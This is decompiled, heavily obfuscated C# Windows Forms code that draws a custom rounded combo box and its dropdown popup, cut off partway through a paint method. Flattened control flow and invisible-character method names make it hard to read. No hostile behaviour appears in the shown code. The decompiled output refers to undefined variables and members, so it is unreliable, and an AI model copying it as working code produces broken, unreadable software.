using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.Drawing.Text;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;

internal static class _LA
{
	public sealed class _jF
	{
		public string _9e;

		public string _Nf;

		public bool _Ec;

		public Color _Pj;

		public Color _AK;

		public Color _Pk;

		public Color _dI;

		public Color _Kh;

		public Color _UD;

		public Color _hH;

		public Color _Af;

		public Color _Tj;

		public _jF(string P_0, string P_1, bool P_2, string P_3, string P_4, string P_5, string P_6, string P_7, string P_8, string P_9, string P_10, string P_11)
		{
			_9e = P_0;
			_Nf = P_1;
			_Ec = P_2;
			_Pj = ColorTranslator.FromHtml(P_3);
			_AK = ColorTranslator.FromHtml(P_4);
			_Pk = ColorTranslator.FromHtml(P_5);
			_dI = ColorTranslator.FromHtml(P_6);
			_Kh = ColorTranslator.FromHtml(P_7);
			_UD = ColorTranslator.FromHtml(P_8);
			_hH = ColorTranslator.FromHtml(P_9);
			_Af = ColorTranslator.FromHtml(P_10);
			_Tj = ColorTranslator.FromHtml(P_11);
		}

		static Color _206F_200B_202A_206C_202E_200E_206F_206B_206F_200F_206B_200B_202B_200B_206B_206F_202A_206B_206C_200F_206B_206B_200C_202C_200B_202B_206D_206A_200C_206F_202E_206B_202B_206A_206C_202A_206C_206B_200D_202B_202E(string P_0)
		{
			return ColorTranslator.FromHtml(P_0);
		}
	}

	private delegate bool _iH(IntPtr h, IntPtr l);

	public sealed class _LK : Form
	{
		protected override CreateParams CreateParams
		{
			get
			{
				CreateParams createParams = base.CreateParams;
				createParams.ClassStyle |= 131072;
				return createParams;
			}
		}

		static int _200E_206D_206F_200B_200B_202B_206B_200C_202E_200B_202D_206F_200D_206C_200C_206E_206B_206E_206D_202A_200F_202C_202E_202E_200D_206D_206F_202B_206B_200B_200C_206F_200B_200B_206D_206F_202B_200B_206E_202A_202E(CreateParams P_0)
		{
			return P_0.ClassStyle;
		}

		static void _206E_206A_202E_202B_202C_202B_202C_206F_206D_206C_206E_202C_202D_202A_200F_202C_206A_200D_202C_200B_200C_206E_206D_202B_206F_200F_202A_206C_202D_206D_200D_202E_202C_200F_202C_200D_200B_206C_206B_200C_202E(CreateParams P_0, int P_1)
		{
			P_0.ClassStyle = P_1;
		}
	}

	private sealed class _MI : ComboBox
	{
		private _Md _vA;

		protected void _Bd(EventArgs P_0)
		{
			base.OnResize(P_0);
			try
			{
				Region = new Region(_Nd(new Rectangle(0, 0, Width, Height), 9));
				Invalidate();
			}
			catch
			{
			}
		}

		protected void _CF(ref Message P_0)
		{
			if (P_0.Msg == 513)
			{
				goto IL_000d;
			}
			goto IL_0087;
			IL_000d:
			int num = 1505178332;
			goto IL_0012;
			IL_0012:
			int num15 = default;
			Color color2 = default;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x7BBB0F1B)) % 7)
				{
				case 6u:
					break;
				case 4u:
					_RI();
					return;
				case 5u:
					_RI();
					return;
				case 3u:
				{
					int num16;
					int num17;
					if (num15 != 40)
					{
						num16 = -157478048;
						num17 = num16;
					}
					else
					{
						num16 = -1898136447;
						num17 = num16;
					}
					num = num16 ^ (int)(num2 * 29344120);
					continue;
				}
				case 1u:
					goto IL_0087;
				case 2u:
				{
					num15 = P_0.WParam.ToInt32();
					int num18;
					int num19;
					if (num15 != 115)
					{
						num18 = -861021928;
						num19 = num18;
					}
					else
					{
						num18 = -189323769;
						num19 = num18;
					}
					num = num18 ^ ((int)num2 * -2131487382);
					continue;
				}
				default:
					if (P_0.Msg == 15)
					{
						try
						{
							Graphics graphics = CreateGraphics();
							try
							{
								graphics.SmoothingMode = SmoothingMode.AntiAlias;
								GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, Width - 1, Height - 1), 9);
								try
								{
									Region clip = graphics.Clip;
									graphics.SetClip(graphicsPath, CombineMode.Replace);
									SolidBrush solidBrush = new SolidBrush(BackColor);
									try
									{
										graphics.FillRectangle(solidBrush, Width - 32, 0, 31, Height);
									}
									finally
									{
										if (solidBrush != null)
										{
											while (true)
											{
												IL_0150:
												int num3 = 94778683;
												while (true)
												{
													switch ((num2 = (uint)(num3 ^ 0x7BBB0F1B)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_0155;
													case 2u:
														goto IL_0173;
													case 1u:
														goto end_IL_0155;
													}
													goto IL_0150;
													IL_0173:
													((IDisposable)solidBrush).Dispose();
													num3 = (int)(num2 * 1594791533) ^ -1496920075;
													continue;
													end_IL_0155:
													break;
												}
												break;
											}
										}
									}
									Pen pen = new Pen(Color.FromArgb(22, 92, 74, 50), 1f);
									try
									{
										graphics.DrawLine(pen, Width - 32, 5, Width - 32, Height - 6);
									}
									finally
									{
										if (pen != null)
										{
											while (true)
											{
												IL_01cd:
												int num4 = 1914373;
												while (true)
												{
													switch ((num2 = (uint)(num4 ^ 0x7BBB0F1B)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_01d2;
													case 1u:
														goto IL_01f0;
													case 2u:
														goto end_IL_01d2;
													}
													goto IL_01cd;
													IL_01f0:
													((IDisposable)pen).Dispose();
													num4 = (int)(num2 * 1075139799) ^ -1065052828;
													continue;
													end_IL_01d2:
													break;
												}
												break;
											}
										}
									}
									graphics.Clip = clip;
									Pen pen2 = new Pen(_qi, 1f);
									try
									{
										graphics.DrawLine(pen2, 8, 1, Width - 10, 1);
									}
									finally
									{
										if (pen2 != null)
										{
											while (true)
											{
												IL_023a:
												int num5 = 2136862500;
												while (true)
												{
													switch ((num2 = (uint)(num5 ^ 0x7BBB0F1B)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_023f;
													case 2u:
														goto IL_025d;
													case 1u:
														goto end_IL_023f;
													}
													goto IL_023a;
													IL_025d:
													((IDisposable)pen2).Dispose();
													num5 = ((int)num2 * -1870120928) ^ -110164834;
													continue;
													end_IL_023f:
													break;
												}
												break;
											}
										}
									}
									if (!(Tag is Color))
									{
										goto IL_0282;
									}
									Color color = (Color)Tag;
									goto IL_02c8;
									IL_0282:
									int num6 = 214387091;
									goto IL_0287;
									IL_0287:
									switch ((num2 = (uint)(num6 ^ 0x7BBB0F1B)) % 3)
									{
									case 0u:
										break;
									case 2u:
										goto IL_02a5;
									default:
									{
										SolidBrush solidBrush2 = new SolidBrush(color2);
										try
										{
											graphics.FillRectangle(solidBrush2, 0, 0, 7, Height);
										}
										finally
										{
											if (solidBrush2 != null)
											{
												while (true)
												{
													IL_02f1:
													int num7 = 851079408;
													while (true)
													{
														switch ((num2 = (uint)(num7 ^ 0x7BBB0F1B)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_02f6;
														case 1u:
															goto IL_0314;
														case 2u:
															goto end_IL_02f6;
														}
														goto IL_02f1;
														IL_0314:
														((IDisposable)solidBrush2).Dispose();
														num7 = (int)(num2 * 1289000855) ^ -2093738682;
														continue;
														end_IL_02f6:
														break;
													}
													break;
												}
											}
										}
										Pen pen3 = new Pen(ControlPaint.Dark(color2, 0.3f), 2f);
										try
										{
											graphics.DrawPath(pen3, graphicsPath);
										}
										finally
										{
											if (pen3 != null)
											{
												while (true)
												{
													IL_0353:
													int num8 = 1965484772;
													while (true)
													{
														switch ((num2 = (uint)(num8 ^ 0x7BBB0F1B)) % 3)
														{
														case 2u:
															break;
														default:
															goto end_IL_0358;
														case 1u:
															goto IL_0376;
														case 0u:
															goto end_IL_0358;
														}
														goto IL_0353;
														IL_0376:
														((IDisposable)pen3).Dispose();
														num8 = ((int)num2 * -1763929379) ^ -1447191130;
														continue;
														end_IL_0358:
														break;
													}
													break;
												}
											}
										}
										goto end_IL_0114;
									}
									}
									goto IL_0282;
									IL_02a5:
									color = Color.FromArgb(255, 226, 166, 82);
									goto IL_02c8;
									IL_02c8:
									color2 = color;
									num6 = 910579776;
									goto IL_0287;
									end_IL_0114:;
								}
								finally
								{
									if (graphicsPath != null)
									{
										while (true)
										{
											IL_0393:
											int num9 = 419339727;
											while (true)
											{
												switch ((num2 = (uint)(num9 ^ 0x7BBB0F1B)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_0398;
												case 1u:
													goto IL_03b6;
												case 2u:
													goto end_IL_0398;
												}
												goto IL_0393;
												IL_03b6:
												((IDisposable)graphicsPath).Dispose();
												num9 = ((int)num2 * -1322788676) ^ -562704574;
												continue;
												end_IL_0398:
												break;
											}
											break;
										}
									}
								}
								int num10 = Width - 16;
								int num11 = Height / 2;
								Pen pen4 = new Pen(_vF, 2f);
								try
								{
									pen4.StartCap = LineCap.Round;
									while (true)
									{
										IL_03fb:
										int num12 = 1138038533;
										while (true)
										{
											switch ((num2 = (uint)(num12 ^ 0x7BBB0F1B)) % 4)
											{
											case 0u:
												break;
											default:
												goto end_IL_0400;
											case 2u:
												pen4.EndCap = LineCap.Round;
												num12 = (int)((num2 * 1795182135) ^ 0x65AED148);
												continue;
											case 1u:
												graphics.DrawLines(pen4, new Point[3]
												{
													new Point(num10 - 5, num11 - 2),
													new Point(num10, num11 + 3),
													new Point(num10 + 5, num11 - 2)
												});
												num12 = ((int)num2 * -1798861735) ^ -1716812203;
												continue;
											case 3u:
												goto end_IL_0400;
											}
											goto IL_03fb;
											continue;
											end_IL_0400:
											break;
										}
										break;
									}
								}
								finally
								{
									if (pen4 != null)
									{
										while (true)
										{
											IL_04b4:
											int num13 = 676352270;
											while (true)
											{
												switch ((num2 = (uint)(num13 ^ 0x7BBB0F1B)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_04b9;
												case 1u:
													goto IL_04d7;
												case 2u:
													goto end_IL_04b9;
												}
												goto IL_04b4;
												IL_04d7:
												((IDisposable)pen4).Dispose();
												num13 = (int)((num2 * 450007176) ^ 0x67398B40);
												continue;
												end_IL_04b9:
												break;
											}
											break;
										}
									}
								}
							}
							finally
							{
								if (graphics != null)
								{
									while (true)
									{
										IL_04f4:
										int num14 = 1004123794;
										while (true)
										{
											switch ((num2 = (uint)(num14 ^ 0x7BBB0F1B)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_04f9;
											case 1u:
												goto IL_0517;
											case 2u:
												goto end_IL_04f9;
											}
											goto IL_04f4;
											IL_0517:
											((IDisposable)graphics).Dispose();
											num14 = (int)((num2 * 2079982869) ^ 0x4F38605);
											continue;
											end_IL_04f9:
											break;
										}
										break;
									}
								}
							}
						}
						catch
						{
						}
					}
					base.WndProc(ref P_0);
					return;
				}
				break;
			}
			goto IL_000d;
			IL_0087:
			int num20;
			if (P_0.Msg != 256)
			{
				num = 1649617400;
				num20 = num;
			}
			else
			{
				num = 1681242408;
				num20 = num;
			}
			goto IL_0012;
		}

		private void _RI()
		{
			try
			{
				if (_vA != null)
				{
					goto IL_000d;
				}
				goto IL_009e;
				IL_000d:
				int num = -1767510820;
				goto IL_0012;
				IL_0012:
				int num3 = default;
				string[] array = default;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -2094805209)) % 12)
					{
					case 5u:
						break;
					case 11u:
						num3 = 0;
						num = ((int)num2 * -68518292) ^ -1875497286;
						continue;
					case 9u:
						num = ((int)num2 * -968581426) ^ 0x1373A477;
						continue;
					case 0u:
						_vA.Show(FindForm());
						num = (int)((num2 * 1907230612) ^ 0x3C247D7E);
						continue;
					case 4u:
						goto IL_009e;
					case 3u:
						_vA.Close();
						_vA = null;
						num = (int)(num2 * 532879800) ^ -88665649;
						continue;
					case 10u:
						array[num3] = Convert.ToString(Items[num3]);
						num = -903026123;
						continue;
					case 8u:
						_vA._QB += (int P_0) =>
						{
							try
							{
								SelectedIndex = P_0;
							}
							catch
							{
							}
						};
						num = -268631109;
						continue;
					case 6u:
						goto IL_0122;
					case 7u:
					{
						Point point = PointToScreen(new Point(0, Height));
						_vA = new _Md(array, SelectedIndex, Width, point, this);
						num = ((int)num2 * -235594381) ^ 0x644C0B52;
						continue;
					}
					case 2u:
						num3++;
						num = ((int)num2 * -1317450502) ^ 0x48B72A7D;
						continue;
					default:
						_vA.Focus();
						return;
					}
					break;
					IL_0122:
					int num4;
					if (num3 < Items.Count)
					{
						num = -283610063;
						num4 = num;
					}
					else
					{
						num = -499192952;
						num4 = num;
					}
				}
				goto IL_000d;
				IL_009e:
				array = new string[Items.Count];
				num = -977791036;
				goto IL_0012;
			}
			catch
			{
			}
		}

		[CompilerGenerated]
		private void _db(int P_0)
		{
			try
			{
				SelectedIndex = P_0;
			}
			catch
			{
			}
		}

		static int _202A_200B_202E_202D_206B_206B_200C_206E_202A_202B_202E_202B_206B_200F_206C_206B_206E_206C_202D_202B_206C_200D_206F_202D_206A_206A_200E_206E_206C_206A_206C_206E_206C_206C_202B_206F_200C_202B_200D_206D_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206D_200E_200D_206E_206C_202D_206A_206C_200C_202A_202A_200B_202E_202A_200E_206F_206C_206D_206C_200D_202E_202A_200B_206B_200C_200E_200E_206C_200F_200E_200C_202B_206F_202E_206D_206F_202C_206A_206B_200D_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Region _206C_200D_202A_202B_206B_202A_200D_200F_200F_206B_202A_206B_200C_202C_202A_206C_200E_206E_206E_200F_202D_202D_202E_200D_202B_206C_200D_202C_206D_200F_206C_206A_202E_200B_202C_206D_202A_200F_200C_206C_202E(GraphicsPath P_0)
		{
			return new Region(P_0);
		}

		static void _202C_200F_202C_206C_206E_202B_202B_206E_206E_202E_202C_200F_206E_206D_206A_206E_206D_202E_206A_206A_200B_200C_202B_206E_202D_202A_206B_206B_200E_206B_202A_206B_202E_206E_206B_206D_206F_206F_202A_206A_202E(Control P_0, Region P_1)
		{
			P_0.Region = P_1;
		}

		static void _206D_202A_206B_200D_202B_206A_202E_200D_202C_206D_206F_202C_206C_206B_202D_200B_200C_202C_206C_202E_200B_206A_206D_206F_200E_200E_202C_200C_206F_202C_202C_202D_206A_200E_200C_202D_202E_202D_202C_206F_202E(Control P_0)
		{
			P_0.Invalidate();
		}

		static Graphics _202C_206D_202D_202C_202E_200C_200F_202A_206C_202C_202C_202A_206B_202D_206C_206B_206E_202A_200D_206E_206C_206B_206C_202B_200C_206A_202D_202D_206C_202A_206E_200B_200D_200C_202C_200B_200F_206A_200C_206E_202E(Control P_0)
		{
			return P_0.CreateGraphics();
		}

		static void _200D_206F_200D_202C_202A_202A_200E_200E_206B_202A_206B_200E_200B_200E_200E_202C_206B_200E_206E_206D_202D_202D_206E_202C_202D_206D_200D_202C_202B_200D_200F_206B_200E_200D_202A_202C_202A_206E_206F_206D_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static Region _206C_200C_206C_200F_206C_206D_206A_200F_202D_206A_202E_206A_202C_202D_206C_202D_206E_206D_206B_206B_202E_206E_206C_200F_206A_202E_202B_202A_206E_202D_206F_200F_206F_200D_206A_202A_202E_200F_206A_200C_202E(Graphics P_0)
		{
			return P_0.Clip;
		}

		static void _202B_206F_200E_202B_206B_206D_206F_202C_206B_202C_202E_200D_206C_206A_200B_206D_206E_206D_206B_206A_202B_200D_200E_206B_202A_206A_200D_200D_202C_202D_202D_200C_200C_206B_202E_200F_202D_200E_200E_206F_202E(Graphics P_0, GraphicsPath P_1, CombineMode P_2)
		{
			P_0.SetClip(P_1, P_2);
		}

		static Color _202D_200D_202B_200D_202A_206F_200B_202A_202C_206F_200E_200E_206E_202C_202E_206A_206D_200B_202A_200E_206B_202B_206E_206D_200E_200B_200C_206E_206D_200C_200C_200F_200E_200F_206D_200D_200D_200E_206B_206A_202E(Control P_0)
		{
			return P_0.BackColor;
		}

		static SolidBrush _206C_200F_200F_206C_200E_202C_202E_206F_200C_200B_200C_206D_202A_206D_202B_206A_200D_202D_200D_202B_202D_200E_200B_206A_202B_200E_206E_206E_200B_200F_200E_202B_200E_206B_206D_202C_202D_206F_206B_206F_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _206F_202E_200E_206E_202E_206A_206B_200E_202A_206E_200C_206B_206A_206B_200D_200F_200D_200E_200F_206E_206E_206C_206E_200F_206A_206D_200E_206B_206B_202A_200C_200E_200B_202E_206C_206D_200E_200D_206D_200C_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillRectangle(P_1, P_2, P_3, P_4, P_5);
		}

		static void _206A_202E_200D_200C_206F_200B_202B_200D_200F_206F_206E_200D_202E_200D_200E_202B_202E_206F_202D_202B_206E_200D_202B_200E_206D_202A_206A_200B_206F_202B_206B_202D_202B_200B_206E_200E_200F_200E_202E_206B_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static Pen _202A_206B_206A_202A_202B_200C_200F_206E_206C_200D_206E_200B_200F_206F_206B_202E_202B_200C_206E_202B_200D_200C_200B_202D_206F_200B_202B_202B_206A_202C_206B_200D_200E_200F_206B_206C_200B_202B_200E_200E_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202D_200C_200C_206F_206C_202D_200B_206D_200F_206E_200B_202B_200C_200D_200B_200D_202E_206F_202D_202C_206C_202B_200F_200E_200D_206F_200E_206A_200D_200E_206D_202E_206D_206C_200C_206A_206F_202A_200E_200E_202E(Graphics P_0, Pen P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.DrawLine(P_1, P_2, P_3, P_4, P_5);
		}

		static void _200B_206F_202E_202D_206E_202A_200F_206E_206E_202D_202C_202B_206E_202E_202E_200B_202D_202D_206E_206D_206B_200B_200E_202C_206D_206A_202B_200D_202A_200E_206D_206B_202A_206F_200D_200E_206F_200B_202C_200C_202E(Graphics P_0, Region P_1)
		{
			P_0.Clip = P_1;
		}

		static object _200E_202B_200C_202D_206F_206F_202D_206D_202A_200F_206D_206E_206B_200C_206C_202E_206B_202A_200D_200C_200E_200D_202B_202B_206E_202E_200C_206D_202A_200C_202B_202D_200F_202A_200D_206C_202C_200E_206D_200E_202E(Control P_0)
		{
			return P_0.Tag;
		}

		static Color _202D_200D_206B_200B_206B_200C_206E_200C_202D_206E_206F_202A_206F_202E_202C_202C_200F_206A_206A_206F_200F_206E_202D_206D_202B_202B_202B_202D_206D_206E_200D_206F_206D_206E_206D_206C_206B_200C_202C_206C_202E(Color P_0, float P_1)
		{
			return ControlPaint.Dark(P_0, P_1);
		}

		static void _206A_200B_200F_200B_206B_200B_206F_200D_206B_206C_202A_206E_206D_200E_200C_206B_202C_202A_206F_202E_206D_206E_202D_202D_206D_206C_202B_206B_202C_200B_206F_202A_206F_206F_200E_202E_202B_200C_200D_202A_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _206D_200C_200B_200C_200E_206F_206C_206B_206E_206A_202A_206B_206B_202C_206A_202B_202C_202A_206B_202C_206B_200B_202E_206E_206F_202E_206B_206B_200F_206A_206B_206D_202A_200F_206B_200F_202D_200F_202B_200D_202E(Pen P_0, LineCap P_1)
		{
			P_0.StartCap = P_1;
		}

		static void _200E_200D_206B_200E_202B_206C_202C_200B_200C_202D_202A_200B_206D_202E_202E_200D_200E_200D_200C_200B_200F_200C_200E_200D_206B_202B_206E_206C_200E_202A_202B_202C_200C_206D_202B_206D_202D_200E_202B_200C_202E(Pen P_0, LineCap P_1)
		{
			P_0.EndCap = P_1;
		}

		static void _202A_206D_206D_200B_200D_206D_202E_202E_206E_200D_200C_202D_200D_200B_206A_206C_202D_200E_202D_206B_202D_202D_200C_200F_200F_200F_200B_200B_202B_200D_202C_206E_202D_200F_200C_206D_206B_202D_202D_206E_202E(Graphics P_0, Pen P_1, Point[] P_2)
		{
			P_0.DrawLines(P_1, P_2);
		}

		static void _200D_200F_200F_206F_200D_200C_206A_206E_206A_202B_200B_200D_206B_200C_206A_206E_202C_202A_202A_200C_206B_200F_200B_202C_200C_202B_200F_200D_200C_202A_202A_200B_206D_202E_206D_206A_206B_206E_206A_206D_202E(Form P_0)
		{
			P_0.Close();
		}

		static ObjectCollection _202B_202C_202B_200C_200C_200D_206F_202D_202E_202D_202B_200B_200C_200B_202B_202D_200B_206E_206E_200C_206F_206E_202D_200E_206F_206F_202C_206F_206C_206B_202B_200E_206D_202B_200C_200D_202B_202B_200E_202A_202E(ComboBox P_0)
		{
			return P_0.Items;
		}

		static int _206B_206E_202E_206B_200B_202A_200E_206A_202D_202E_206E_206B_206F_206B_200E_202E_206E_206E_206C_206B_200C_206D_202C_200F_202E_206A_202C_200D_200C_200B_202D_200F_206D_200F_200F_200E_206A_206F_202B_202E_202E(ObjectCollection P_0)
		{
			return P_0.Count;
		}

		static object _206E_200B_200C_206B_200C_200D_206C_206F_206F_200E_202B_206B_206F_200D_202D_200B_202B_202C_206D_206A_202B_200F_206E_202C_202C_206E_200B_206D_202E_206F_206A_206F_202E_202C_200C_202B_206D_206F_202A_202D_202E(ObjectCollection P_0, int P_1)
		{
			return P_0[P_1];
		}

		static string _206B_200B_200F_200E_202C_206C_200D_202D_206A_200E_202C_202A_200F_206B_200D_206B_206D_200E_206B_200D_202E_200E_202A_200B_200F_206C_206A_202B_206F_200B_200D_202C_206A_200F_206D_202A_206D_202A_202E_200F_202E(object P_0)
		{
			return Convert.ToString(P_0);
		}

		static Point _202B_202A_206A_202C_202E_202E_206A_202C_202C_206F_206D_200F_202C_200C_202D_206A_202B_202C_206D_202B_200E_206D_200E_202A_206F_202A_206F_206D_206B_202C_202A_202A_202E_206C_206C_206C_202E_200D_206A_206F_202E(Control P_0, Point P_1)
		{
			return P_0.PointToScreen(P_1);
		}

		static int _200B_200C_202C_200C_206C_206B_206D_206C_200B_206C_202D_200D_206A_200F_200E_200E_202B_202C_206D_202B_200D_202D_202D_206D_202A_202E_206A_206C_200F_206A_200E_200D_200C_202C_202E_200D_200E_206F_206C_202A_202E(ListControl P_0)
		{
			return P_0.SelectedIndex;
		}

		static Form _206A_200E_200D_206F_200D_206C_206C_206E_202A_202E_200E_200C_202C_200B_202A_206F_200D_206F_206A_202A_202E_200C_206E_200F_202E_206B_200B_202D_202C_200D_200C_206F_206F_200C_206F_202D_200B_206B_202E_202B_202E(Control P_0)
		{
			return P_0.FindForm();
		}

		static void _206E_202C_202B_202C_202A_206B_206B_202D_200C_202A_202E_202C_202B_206C_200B_202B_206B_206A_202E_200D_206D_202A_200C_206E_200B_206D_200B_200E_200F_206E_200C_206C_206D_206D_200C_200D_206E_200C_206F_202C_202E(Form P_0, IWin32Window P_1)
		{
			P_0.Show(P_1);
		}

		static bool _206F_202D_206D_206A_206B_200B_200C_206A_202A_206C_202D_200D_200B_200D_206B_202D_200F_200E_200B_202D_206E_200F_202C_202A_202C_206B_206B_202C_206B_200E_202D_200B_200E_202A_206C_206F_206B_202B_206E_206C_202E(Control P_0)
		{
			return P_0.Focus();
		}

		static void _206F_206C_206D_202D_206A_200F_206B_200D_202A_200D_202D_200C_202D_206D_200E_200D_206D_202B_206E_206F_206E_202D_202E_202B_206A_200D_206A_200B_200E_202B_206B_200F_200C_206B_202B_202C_202E_200E_202B_206E_202E(ListControl P_0, int P_1)
		{
			P_0.SelectedIndex = P_1;
		}
	}

	public sealed class _Md : Form
	{
		private const int _kA = 30;

		private const int _yd = 5;

		private readonly string[] _9k;

		private int _1L;

		private int _Gj = -1;

		private Action<int> m__QB;

		protected override CreateParams CreateParams
		{
			get
			{
				CreateParams createParams = base.CreateParams;
				createParams.ClassStyle |= 131072;
				return createParams;
			}
		}

		public event Action<int> _QB
		{
			add
			{
				Action<int> action = this.m__QB;
				Action<int> action2 = default;
				Action<int> value2 = default;
				while (true)
				{
					int num = 281869150;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ 0x6D761FE8)) % 5)
						{
						case 3u:
							break;
						default:
							return;
						case 1u:
							action2 = action;
							value2 = (Action<int>)Delegate.Combine(action2, b);
							num = 1078291283;
							continue;
						case 0u:
						{
							int num3;
							int num4;
							if ((object)action == action2)
							{
								num3 = 439417786;
								num4 = num3;
							}
							else
							{
								num3 = 1002953194;
								num4 = num3;
							}
							num = num3 ^ ((int)num2 * -886663668);
							continue;
						}
						case 4u:
							action = Interlocked.CompareExchange(ref this.m__QB, value2, action2);
							num = ((int)num2 * -847653430) ^ 0x50751F69;
							continue;
						case 2u:
							return;
						}
						break;
					}
				}
			}
			remove
			{
				Action<int> action = this.m__QB;
				Action<int> action2 = default;
				Action<int> value2 = default;
				while (true)
				{
					int num = -441687505;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -1702948790)) % 4)
						{
						case 2u:
							break;
						default:
							return;
						case 1u:
							action2 = action;
							value2 = (Action<int>)Delegate.Remove(action2, value3);
							num = -1462466078;
							continue;
						case 0u:
						{
							action = Interlocked.CompareExchange(ref this.m__QB, value2, action2);
							int num3;
							int num4;
							if ((object)action == action2)
							{
								num3 = -1146291223;
								num4 = num3;
							}
							else
							{
								num3 = -218779201;
								num4 = num3;
							}
							num = num3 ^ (int)(num2 * 285326570);
							continue;
						}
						case 3u:
							return;
						}
						break;
					}
				}
			}
		}

		public _Md(string[] P_0, int P_1, int P_2, Point P_3, Control P_4)
		{
			int num3 = default;
			Rectangle workingArea = default;
			while (true)
			{
				int num = -404477388;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -920574566)) % 13)
					{
					case 6u:
						break;
					case 2u:
						KeyPreview = true;
						num3 = _9k.Length * 30 + 10;
						num = ((int)num2 * -969693952) ^ 0x5197BC75;
						continue;
					case 11u:
						_1L = P_1;
						num = ((int)num2 * -1412687336) ^ 0x698A41EC;
						continue;
					case 9u:
					{
						workingArea = Screen.FromControl(P_4).WorkingArea;
						int num4;
						int num5;
						if (P_3.Y + num3 > workingArea.Bottom)
						{
							num4 = -1271558434;
							num5 = num4;
						}
						else
						{
							num4 = -608573485;
							num5 = num4;
						}
						num = num4 ^ (int)(num2 * 447601121);
						continue;
					}
					case 0u:
						Location = P_3;
						num = -1633496612;
						continue;
					case 7u:
					{
						int num6;
						int num7;
						if (P_3.Y - num3 - P_4.Height > workingArea.Top)
						{
							num6 = 464931235;
							num7 = num6;
						}
						else
						{
							num6 = 1192594536;
							num7 = num6;
						}
						num = num6 ^ (int)(num2 * 53174684);
						continue;
					}
					case 10u:
						_9k = P_0 ?? new string[0];
						num = -1651696939;
						continue;
					case 8u:
						DoubleBuffered = true;
						num = (int)((num2 * 2054498671) ^ 0x47D69A81);
						continue;
					case 1u:
						ShowInTaskbar = false;
						StartPosition = FormStartPosition.Manual;
						num = ((int)num2 * -810132484) ^ -1379272819;
						continue;
					case 4u:
						FormBorderStyle = FormBorderStyle.None;
						num = ((int)num2 * -1985662547) ^ -1983301902;
						continue;
					case 12u:
						BackColor = _jI;
						num = (int)((num2 * 300008851) ^ 0x507956C3);
						continue;
					case 5u:
						P_3 = new Point(P_3.X, P_4.PointToScreen(new Point(0, 0)).Y - num3);
						num = ((int)num2 * -565907782) ^ -1715949394;
						continue;
					default:
						Size = new Size(Math.Max(P_2, 160), num3);
						SetStyle(ControlStyles.UserPaint | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
						Deactivate += delegate
						{
							try
							{
								Close();
							}
							catch
							{
							}
						};
						return;
					}
					break;
				}
			}
		}

		protected void _6A(EventArgs P_0)
		{
			base.OnShown(P_0);
			try
			{
				Region = new Region(_Nd(new Rectangle(0, 0, Width, Height), 10));
			}
			catch
			{
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		protected void _hJ(PaintEventArgs P_0)
		{
			Graphics graphics = P_0.Graphics;
			Rectangle rectangle = default;
			Rectangle rectangle2 = default;
			while (true)
			{
				int num = 1345225210;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x1980933)) % 4)
					{
					case 2u:
						break;
					case 1u:
						graphics.SmoothingMode = SmoothingMode.AntiAlias;
						num = (int)((num2 * 936184159) ^ 0x716078C7);
						continue;
					case 3u:
						graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
						num = ((int)num2 * -418413022) ^ -1323830291;
						continue;
					default:
					{
						SolidBrush solidBrush = new SolidBrush(_jI);
						try
						{
							graphics.FillRectangle(solidBrush, 0, 0, Width, Height);
						}
						finally
						{
							if (solidBrush != null)
							{
								while (true)
								{
									IL_0081:
									int num3 = 1227128399;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ 0x1980933)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_0086;
										case 2u:
											goto IL_00a4;
										case 1u:
											goto end_IL_0086;
										}
										goto IL_0081;
										IL_00a4:
										((IDisposable)solidBrush).Dispose();
										num3 = (int)((num2 * 1164127955) ^ 0x9D932B7);
										continue;
										end_IL_0086:
										break;
									}
									break;
								}
							}
						}
						StringFormat stringFormat = new StringFormat();
						try
						{
							stringFormat.LineAlignment = StringAlignment.Center;
							Font font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 10.5f);
							try
							{
								Font font2 = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 10.5f, FontStyle.Bold);
								try
								{
									int num4 = 0;
									while (true)
									{
										IL_00fb:
										int num5 = 905859606;
										while (true)
										{
											int num9;
											switch ((num2 = (uint)(num5 ^ 0x1980933)) % 6)
											{
